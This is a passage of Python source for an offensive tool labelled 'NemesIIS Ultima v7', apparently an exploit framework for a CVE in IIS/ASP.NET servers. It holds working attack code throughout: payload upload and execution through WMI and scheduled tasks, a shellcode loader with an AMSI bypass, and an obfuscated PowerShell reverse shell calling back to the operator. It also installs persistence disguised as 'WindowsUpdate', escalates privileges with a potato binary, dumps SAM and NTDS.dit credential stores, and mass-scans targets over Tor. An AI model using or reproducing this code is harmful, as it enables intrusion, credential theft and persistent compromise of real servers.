        bad("read local failed: %s" % exc); return 1

    remote = args.remote_path or (
        getattr(args, "temp_dir", DEFAULT_TEMP_DIR).rstrip("\\")
        + "\\" + os.path.basename(args.local_file))
    extra = (" " + args.args) if args.args else ""

    if method in ("shellcode", "shellcode-direct"):
        # Skip stager.bin upload in URL mode
        if stager_url:
            info("URL mode: download from %s — no stager upload" % stager_url)
        else:
            info("uploading %d bytes -> %s" % (len(data), remote))
            if not e.upload(remote, data): bad("stager upload failed"); return 1
            good("uploaded")

        debug_log = None
        if getattr(args, "debug_loader", False):
            debug_log = "C:\\Windows\\Temp\\sc_debug_" + uuid.uuid4().hex[:6] + ".log"
            info("debug checkpoints -> %s" % debug_log)

        loader_script = _build_loader_script(remote, stager_url, debug_log,
                                             getattr(args, "am_si", False))

        # v7 CRITICAL FIX: upload .ps1 to disk, run via -File
        ps_file = "C:\\Windows\\Temp\\sc_" + uuid.uuid4().hex[:6] + ".ps1"
        info("uploading PS loader (%d bytes) -> %s" % (len(loader_script), ps_file))
        if not e.upload(ps_file, loader_script.encode("utf-8")):
            bad("PS loader upload failed"); return 1
        good("PS loader uploaded")

        file_cmd = 'powershell -nop -NonI -w hidden -ExecutionPolicy Bypass -File "' + ps_file + '"'
        if method == "shellcode-direct":
            exec_cmd = file_cmd
            info("shellcode-direct: -File via cmd (apppool, no WMI)")
        else:
            wmi_cmd = "([wmiclass]'Win32_Process').Create('" + file_cmd.replace("'", "''") + "')"
            enc = base64.b64encode(wmi_cmd.encode("utf-16-le")).decode()
            exec_cmd = 'powershell -nop -NonI -w hidden -EncodedCommand ' + enc
            info("shellcode: -File via WMI (survives recycle)")

    elif method in ("wmi-ps", "wmic-ps"):
        info("uploading %d bytes -> %s" % (len(data), remote))
        if not e.upload(remote, data): bad("upload failed"); return 1
        good("uploaded")
        cmdline = '"%s"%s' % (remote, extra)
        escaped = cmdline.replace("'", "''")
        wmi_cmd = "([wmiclass]'Win32_Process').Create('%s')" % escaped
        enc = base64.b64encode(wmi_cmd.encode("utf-16-le")).decode()
        exec_cmd = 'powershell -nop -NonI -w hidden -EncodedCommand ' + enc

    elif method == "wmi":
        info("uploading %d bytes -> %s" % (len(data), remote))
        if not e.upload(remote, data): bad("upload failed"); return 1
        good("uploaded")
        exec_cmd = 'wmic process call create "%s%s"' % (remote, extra)

    elif method == "schtasks":
        info("uploading %d bytes -> %s" % (len(data), remote))
        if not e.upload(remote, data): bad("upload failed"); return 1
        good("uploaded")
        tn = "svc" + uuid.uuid4().hex[:6]
        exec_cmd = ('schtasks /create /tn "%s" /tr "\\"%s\\"%s" /sc once /st 23:59 /f'
                    ' & schtasks /run /tn "%s"' % (tn, remote, extra, tn))

    elif method == "start":
        info("uploading %d bytes -> %s" % (len(data), remote))
        if not e.upload(remote, data): bad("upload failed"); return 1
        good("uploaded")
        exec_cmd = 'cmd /c start "" "%s"%s' % (remote, extra)

    elif method == "direct":
        info("uploading %d bytes -> %s" % (len(data), remote))
        if not e.upload(remote, data): bad("upload failed"); return 1
        good("uploaded")
        exec_cmd = '"%s"%s' % (remote, extra)

    else:
        bad("unknown method: %s" % method); return 1

    info("executing (method=%s): %s" % (method, exec_cmd[:100]))
    out = e.execute(exec_cmd, shell_type="cmd")
    if out:
        sys.stdout.write(out)
        if not out.endswith("\n"): sys.stdout.write("\n")
    good("executed")

    if debug_log:
        time.sleep(3)
        info("reading %s" % debug_log)
        out = e.execute('type "' + debug_log + '"', shell_type="cmd")
        if out and out.strip():
            sys.stdout.write("--- debug checkpoints ---\n")
            sys.stdout.write(out)
            if not out.endswith("\n"): sys.stdout.write("\n")
        else:
            warn("no debug log — PS may not have started (check exec output above)")
    return 0

def _make_rev_ps(lhost, lport):
    ps = (
        "$c=New-Object Net.Sockets.TcpClient('%s',%d);"
        "$s=$c.GetStream();$r=New-Object IO.StreamReader($s);"
        "$w=New-Object IO.StreamWriter($s);$w.AutoFlush=$true;"
        "$w.Write('PS> ');"
        "while(($l=$r.ReadLine()) -ne $null){"
        "$o=(iex $l 2>&1|Out-String);$w.WriteLine($o);$w.Write('PS> ')}"
    ) % (lhost, lport)
    return _obfuscate_ps(ps)

def cmd_rev(args):
    lhost = args.lhost; lport = args.lport
    if ":" in lhost: lhost, _, p = lhost.rpartition(":"); lport = int(p)
    if lhost == "auto":
        host = urlsplit(args.target).hostname
        port = urlsplit(args.target).port or 80
        try:
            s = socket.create_connection((host, port), timeout=8)
            lhost = s.getsockname()[0]; s.close()
        except Exception: bad("could not detect egress IP"); return 1
    if not 1 <= lport <= 65535: bad("invalid port"); return 1
    e = _mk(args)
    if not e.resolve(): bad("no usable technique"); return 2
    ps = _make_rev_ps(lhost, lport)
    if getattr(args, "am_si", False): ps = AMSI_BYPASS + ps
    enc = base64.b64encode(ps.encode("utf-16-le")).decode()
    cmd = "powershell -nop -NonI -w hidden -EncodedCommand " + enc

    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try: srv.bind(("0.0.0.0", lport))
    except OSError as exc: bad("bind %d: %s" % (lport, exc)); return 1
    srv.listen(1); srv.settimeout(args.wait)
    info("listening 0.0.0.0:%d — callback %s:%d" % (lport, lhost, lport))

    def fire():
        time.sleep(0.3); info("sending payload")
        try: e.execute(cmd, shell_type="cmd")
        except Exception as exc: warn("spawn: %s" % exc)
    threading.Thread(target=fire, daemon=True).start()
    try: conn, addr = srv.accept()
    except socket.timeout:
        srv.close(); bad("no callback in %ds" % args.wait); return 1
    srv.close()
    good("callback from %s" % (addr,))
    print("[+] type commands, 'exit' to quit")
    conn.settimeout(None); buf = b""
    try:
        while True:
            while b"PS> " in buf:
                i = buf.index(b"PS> ") + 4
                sys.stdout.write(buf[:i].decode("utf-8", "replace"))
                sys.stdout.flush(); buf = buf[i:]
                try: cl = input()
                except (EOFError, KeyboardInterrupt): return 0
                try: conn.sendall(cl.encode() + b"\r\n")
                except OSError: bad("disconnected"); return 1
            try: d = conn.recv(4096)
            except (KeyboardInterrupt, EOFError, OSError): return 0
            if not d: bad("disconnected"); return 1
            buf += d
    finally:
        try: conn.close()
        except Exception: pass

def cmd_recon(args):
    e = _mk(args)
    if not e.resolve(): bad("no usable technique"); return 2
    st = getattr(args, "shell_type", "cmd") or "cmd"
    cmds = (([("whoami", "whoami /all"), ("hostname", "hostname"),
              ("sysinfo", "systeminfo"), ("ipconfig", "ipconfig /all"),
              ("users", "net user"), ("admins", "net localgroup administrators"),
              ("netstat", "netstat -ano"), ("tasks", "tasklist")]) if st == "cmd" else
            ([("whoami", "whoami"), ("hostname", "hostname"),
              ("sysinfo", "Get-CimInstance Win32_OperatingSystem"),
              ("ipconfig", "ipconfig"), ("users", "Get-LocalUser"),
              ("admins", "Get-LocalGroupMember Administrators"),
              ("netstat", "Get-NetTCPConnection"), ("tasks", "Get-Process")]))
    for label, cmd in cmds:
        info("=== %s ===" % label)
        out = e.execute(cmd, shell_type=st)
        if out:
            sys.stdout.write(out)
            if not out.endswith("\n"): sys.stdout.write("\n")
        print()
    return 0

def cmd_upload(args):
    e = _mk(args)
    if not e.resolve(): bad("no usable technique"); return 2
    try:
        with open(args.local_file, "rb") as fh: data = fh.read()
    except OSError as exc: bad("read: %s" % exc); return 1
    info("uploading %d bytes -> %s" % (len(data), args.remote_path))
    if e.upload(args.remote_path, data): good("uploaded"); return 0
    bad("failed"); return 1

def cmd_download(args):
    e = _mk(args)
    if not e.resolve(): bad("no usable technique"); return 2
    data = e.download(args.remote_path)
    if data is None: bad("failed"); return 1
    try:
        with open(args.local_file, "wb") as fh: fh.write(data)
    except OSError as exc: bad("write: %s" % exc); return 1
    good("wrote %d bytes -> %s" % (len(data), args.local_file))
    return 0

def cmd_persist(args):
    e = _mk(args)
    if not e.resolve(): bad("no usable technique"); return 2
    lhost = args.lhost; lport = args.lport
    if ":" in lhost: lhost, _, p = lhost.rpartition(":"); lport = int(p)
    if lhost == "auto":
        host = urlsplit(args.target).hostname
        port = urlsplit(args.target).port or 80
        try:
            s = socket.create_connection((host, port), timeout=8)
            lhost = s.getsockname()[0]; s.close()
        except Exception: bad("could not detect egress IP"); return 1
    out = e.execute("whoami", shell_type="cmd")
    cur = (out or "").strip()
    info("current user: %s" % cur)
    if "system" not in cur.lower() and not getattr(args, "force", False):
        warn("persist needs SYSTEM. Run 'escalate' first, or --force")
    ps = _make_rev_ps(lhost, lport)
    ps_file = "C:\\Windows\\Temp\\svc.ps1"
    info("uploading PS -> %s" % ps_file)
    if not e.upload(ps_file, ps.encode("utf-8")): bad("script upload failed"); return 1
    ps_cmd = 'powershell -nop -NonI -w hidden -ExecutionPolicy Bypass -File "%s"' % ps_file
    method = getattr(args, "method", "schtasks") or "schtasks"
    if method == "schtasks":
        task = ('schtasks /create /tn "WindowsUpdate" /tr "%s" /sc onlogon /ru System /f') % ps_cmd.replace('"', '\\"')
    elif method == "minute":
        task = ('schtasks /create /tn "WindowsUpdate" /tr "%s" /sc minute /mo 30 /ru System /f') % ps_cmd.replace('"', '\\"')
    elif method == "reg":
        task = ('reg add "HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" '
                '/v WindowsUpdate /t REG_SZ /d "%s" /f') % ps_cmd.replace('"', '\\"')
    else: bad("unknown method"); return 1
    info("installing persistence (%s)" % method)
    out = e.execute(task, shell_type="cmd")
    if out:
        sys.stdout.write(out)
        if not out.endswith("\n"): sys.stdout.write("\n")
    if "Access is denied" in (out or "") or "ERROR:" in (out or ""):
        bad("persistence failed — needs SYSTEM"); return 1
    good("persistence installed"); return 0

def cmd_escalate(args):
    e = _mk(args)
    if not e.resolve(): bad("no usable technique"); return 2
    if not args.potato: bad("--potato PATH required"); return 1
    try:
        with open(args.potato, "rb") as fh: data = fh.read()
    except OSError as exc: bad("read: %s" % exc); return 1
    potato_path = "C:\\Windows\\Temp\\gp_" + uuid.uuid4().hex[:6] + ".exe"
    info("uploading %s (%d bytes)" % (os.path.basename(args.potato), len(data)))
    if not e.upload(potato_path, data): bad("upload failed"); return 1
    good("uploaded -> %s" % potato_path)
    if args.rev_lhost:
        lhost = args.rev_lhost; lport = args.rev_lport
        if ":" in lhost: lhost, _, p = lhost.rpartition(":"); lport = int(p)
        if lhost == "auto":
            host = urlsplit(args.target).hostname
            port = urlsplit(args.target).port or 80
            try:
                s = socket.create_connection((host, port), timeout=8)
                lhost = s.getsockname()[0]; s.close()
            except Exception: bad("could not detect egress IP"); return 1
        ps = _make_rev_ps(lhost, lport)
        enc = base64.b64encode(ps.encode("utf-16-le")).decode()
        run_cmd = ('"%s" -cmd "powershell -nop -NonI -w hidden -EncodedCommand %s"' % (potato_path, enc))
        srv = socket.socket()
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        try: srv.bind(("0.0.0.0", lport))
        except OSError as exc: bad("bind: %s" % exc); return 1
        srv.listen(1); srv.settimeout(120)
        info("listening 0.0.0.0:%d — callback %s:%d" % (lport, lhost, lport))
        def fire():
            time.sleep(0.5); info("running potato")
            try: e.execute(run_cmd, shell_type="cmd")
            except Exception as exc: warn("execute: %s" % exc)
        threading.Thread(target=fire, daemon=True).start()
        try: conn, addr = srv.accept()
        except socket.timeout:
            srv.close(); bad("no callback — potato may have been blocked"); return 1
        srv.close()
        good("SYSTEM callback from %s" % (addr,))
        print("[+] type commands, 'exit' to quit")
        conn.settimeout(None); buf = b""
        try:
            while True:
                while b"PS> " in buf:
                    i = buf.index(b"PS> ") + 4
                    sys.stdout.write(buf[:i].decode("utf-8", "replace"))
                    sys.stdout.flush(); buf = buf[i:]
                    try: cl = input()
                    except (EOFError, KeyboardInterrupt): return 0
                    try: conn.sendall(cl.encode() + b"\r\n")
                    except OSError: bad("disconnected"); return 1
                try: d = conn.recv(4096)
                except (KeyboardInterrupt, EOFError, OSError): return 0
                if not d: bad("disconnected"); return 1
                buf += d
        finally:
            try: conn.close()
            except Exception: pass
    else:
        cmd = args.cmd or "whoami"
        run_cmd = '"%s" -cmd "%s"' % (potato_path, cmd.replace('"', '\\"'))
        info("running: %s" % run_cmd[:80])
        out = e.execute(run_cmd, shell_type="cmd")
        if out:
            sys.stdout.write(out)
            if not out.endswith("\n"): sys.stdout.write("\n")
    return 0

def cmd_loot(args):
    e = _mk(args)
    if not e.resolve(): bad("no usable technique"); return 2
    out = e.execute("whoami", shell_type="cmd")
    cur = (out or "").strip()
    info("current user: %s" % cur)
    if "system" not in cur.lower() and not getattr(args, "force", False):
        warn("loot needs SYSTEM")
        if "administrator" not in cur.lower(): return 1
    loot_dir = "C:\\Windows\\Temp\\nms_" + uuid.uuid4().hex[:6]
    e.execute("mkdir %s" % loot_dir, shell_type="cmd")
    info("loot dir: %s" % loot_dir)
    dumped = []
    for name, hive in [("sam", "SAM"), ("system", "SYSTEM"), ("security", "SECURITY")]:
        cmd = 'reg save HKLM\\%s %s\\%s.hiv /y' % (hive, loot_dir, name)
        info("saving %s" % hive)
        out = e.execute(cmd, shell_type="cmd")
        if out and "successfully" in out.lower():
            dumped.append(("%s.hiv" % name, "%s\\%s.hiv" % (loot_dir, name))); good("  %s.hiv" % name)
        else: warn("  %s: %s" % (hive, (out or "").strip()[:80]))
    out = e.execute("if exist C:\\Windows\\NTDS\\ntds.dit echo FOUND", shell_type="cmd")
    if out and "FOUND" in out:
        good("NTDS.dit present")
        ifm = loot_dir + "\\ifm"
        info("IFM snapshot")
        e.execute('ntdsutil "ac i ntds" "ifm" "create full %s" q q' % ifm, shell_type="cmd")
        time.sleep(3)
        for fn in ("Active Directory\\ntds.dit", "registry\\SYSTEM", "registry\\SECURITY"):
            full = ifm + "\\" + fn
            info("downloading %s" % fn)
            data = e.download(full)
            if data:
                safe = fn.replace("\\", "_"); out_path = "loot_" + safe
                with open(out_path, "wb") as fh: fh.write(data)
                good("  wrote %s (%d bytes)" % (out_path, len(data)))
            else: warn("  %s: failed" % fn)
    for name, path in dumped:
        info("downloading %s" % name)
        data = e.download(path)
        if data:
            out_path = "loot_" + name
            with open(out_path, "wb") as fh: fh.write(data)
            good("  wrote %s (%d bytes)" % (out_path, len(data)))
    info(""); info("crack: secretsdump.py -sam loot_sam.hiv -system loot_system.hiv -security loot_security.hiv LOCAL")
    return 0

def cmd_audit(args):
    e = _mk(args)
    v = None
    try:
        raw = _send_retry(e.target, "/a%22b.aspx", {}, args, tries=1)
        _, body = split_resp(raw)
        m = re.search(rb"ASP\.NET Version:\s*([\d.]+)", body)
        v = m.group(1).decode("ascii") if m else None
    except NetError: pass
    if not v: bad("no version"); return 1
    info("ASP.NET " + v); return 0

def cmd_scan(args):
    try:
        with open(args.file, "r", encoding="utf-8-sig") as fh:
            rows = [ln.strip() for ln in fh if ln.strip() and not ln.startswith("#")]
    except OSError as exc: bad("read: %s" % exc); return 1
    if args.limit: rows = rows[:args.limit]
    if not rows: bad("empty"); return 1
    info("scanning %d targets, %d workers" % (len(rows), args.workers))
    stop = threading.Event(); lock = threading.Lock()
    stat = {"done": 0, "hit": 0}; found = {}
    def work(url):
        if stop.is_set(): return None
        local = copy.copy(args); local.target = url
        try:
            e = Engine(url, local)
            if not e.resolve(force="universal"): return None
            with lock: stat["hit"] += 1
            return (url, e.technique, e.landing)
        except Exception: return None
    ex = ThreadPoolExecutor(max_workers=args.workers)
    t0 = time.time()
    try:
        futs = {ex.submit(work, u): u for u in rows}
        for fut in as_completed(futs):
            if stop.is_set(): break
            try: r = fut.result()
            except Exception: r = None
            with lock: stat["done"] += 1
            if r:
                stop.set(); found = {"url": r[0], "technique": r[1], "landing": r[2]}
                for f in futs: f.cancel()
                break
    finally:
        ex.shutdown(wait=False, cancel_futures=True)
    info("done in %.1fs — checked %d, hits %d" % (time.time() - t0, stat["done"], stat["hit"]))
    if found:
        good("HIT %s  technique=%s" % (found["url"], found["technique"]))
        if args.output:
            with open(args.output, "w", encoding="utf-8") as fh: json.dump(found, fh, indent=2)
        return 0
    return 1

def _target(p): p.add_argument("-t", "--target", required=True)

def _common(p):
    p.add_argument("--timeout", type=float, default=15.0)
    p.add_argument("--proxy"); p.add_argument("--tor", action="store_true")
    p.add_argument("--verify-tls", action="store_true"); p.add_argument("--user-agent", default=None)
    p.add_argument("--base-path", default="/")
    p.add_argument("--technique", choices=["auto", "universal", "page-cookieless", "page"], default="auto")
    p.add_argument("--winsxs", action="append", default=None); p.add_argument("--winsxs-file", default=None)
    p.add_argument("--page", default=None); p.add_argument("--page-path", default=None)
    p.add_argument("--dots", type=int, default=DOTS_DEFAULT)
    p.add_argument("--min-segment", type=int, default=250)
    p.add_argument("--max-segment", type=int, default=MAX_SEGMENT_DEFAULT)
    p.add_argument("--nonce", default=None); p.add_argument("--read-retries", type=int, default=5)
    p.add_argument("--dry-run", action="store_true"); p.add_argument("--verbose", action="store_true")
    p.add_argument("--shell-type", choices=["cmd", "ps"], default="cmd")
    p.add_argument("--temp-dir", default=DEFAULT_TEMP_DIR)
    p.add_argument("--am-si", action="store_true")
    p.add_argument("--jitter", type=float, default=0); p.add_argument("--no-cleanup", action="store_true")

def _preprocess_argv():
    raw = sys.argv[1:]; fixed = []; i = 0
    while i < len(raw):
        if raw[i] == "--args" and i + 1 < len(raw) and raw[i + 1].startswith("-"):
            fixed.append("--args=" + raw[i + 1]); i += 2
        else: fixed.append(raw[i]); i += 1
    sys.argv = [sys.argv[0]] + fixed

def main():
    _preprocess_argv()
    ap = argparse.ArgumentParser(description="NemesIIS Ultima v7 — CVE-2026-142748")
    ap.add_argument("-v", "--verbose", action="store_true")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("check"); _target(p); _common(p); p.set_defaults(func=cmd_check)
    p = sub.add_parser("exec"); _target(p); _common(p); p.add_argument("-c", "--cmd", required=True); p.set_defaults(func=cmd_exec)
    p = sub.add_parser("shell"); _target(p); _common(p); p.set_defaults(func=cmd_shell)

    p = sub.add_parser("run"); _target(p); _common(p)
    p.add_argument("-f", "--local-file", required=True)
    p.add_argument("-p", "--remote-path", default=None)
    p.add_argument("--args", default="")
    p.add_argument("--method",
                   choices=["auto", "direct", "wmi", "wmi-ps", "wmic-ps",
                            "schtasks", "start", "shellcode", "shellcode-direct"],
                   default="auto")
    p.add_argument("--stager-url", default=None)
    p.add_argument("--debug-loader", action="store_true")
    p.set_defaults(func=cmd_run)

    p = sub.add_parser("rev"); _target(p); _common(p)
    p.add_argument("-L", "--lhost", default="auto")
    p.add_argument("-P", "--lport", type=int, default=20099)
    p.add_argument("--wait", type=int, default=90)
    p.set_defaults(func=cmd_rev)

    p = sub.add_parser("recon"); _target(p); _common(p); p.set_defaults(func=cmd_recon)

    p = sub.add_parser("upload"); _target(p); _common(p)
    p.add_argument("-p", "--remote-path", required=True)
    p.add_argument("-f", "--local-file", required=True)
    p.set_defaults(func=cmd_upload)

    p = sub.add_parser("download"); _target(p); _common(p)
    p.add_argument("-p", "--remote-path", required=True)
    p.add_argument("-f", "--local-file", required=True)
    p.set_defaults(func=cmd_download)

    p = sub.add_parser("persist"); _target(p); _common(p)
    p.add_argument("-L", "--lhost", default="auto")
    p.add_argument("-P", "--lport", type=int, default=20099)
    p.add_argument("--method", choices=["schtasks", "reg", "minute"], default="schtasks")
    p.add_argument("--force", action="store_true")
    p.set_defaults(func=cmd_persist)

    p = sub.add_parser("escalate"); _target(p); _common(p)
    p.add_argument("--potato", required=True)
    p.add_argument("-c", "--cmd", default=None)
    p.add_argument("--rev-lhost", default=None)
    p.add_argument("--rev-lport", type=int, default=20099)
    p.set_defaults(func=cmd_escalate)

    p = sub.add_parser("loot"); _target(p); _common(p)
    p.add_argument("--force", action="store_true")
    p.set_defaults(func=cmd_loot)

    p = sub.add_parser("audit"); _target(p); _common(p); p.set_defaults(func=cmd_audit)

    p = sub.add_parser("scan")
    p.add_argument("-f", "--file", required=True)
    p.add_argument("--workers", type=int, default=30)
    p.add_argument("--limit", type=int, default=0)
    p.add_argument("--output", default=None)
    _common(p); p.set_defaults(func=cmd_scan)

    args = ap.parse_args()
    if getattr(args, "tor", False): args.proxy = "socks5://127.0.0.1:9050"
    if not hasattr(args, "user_agent"): args.user_agent = None
    try: return args.func(args)
    except KeyboardInterrupt:
        print("\n[!] interrupted", file=sys.stderr); return 130

if __name__ == "__main__":
    sys.exit(main())
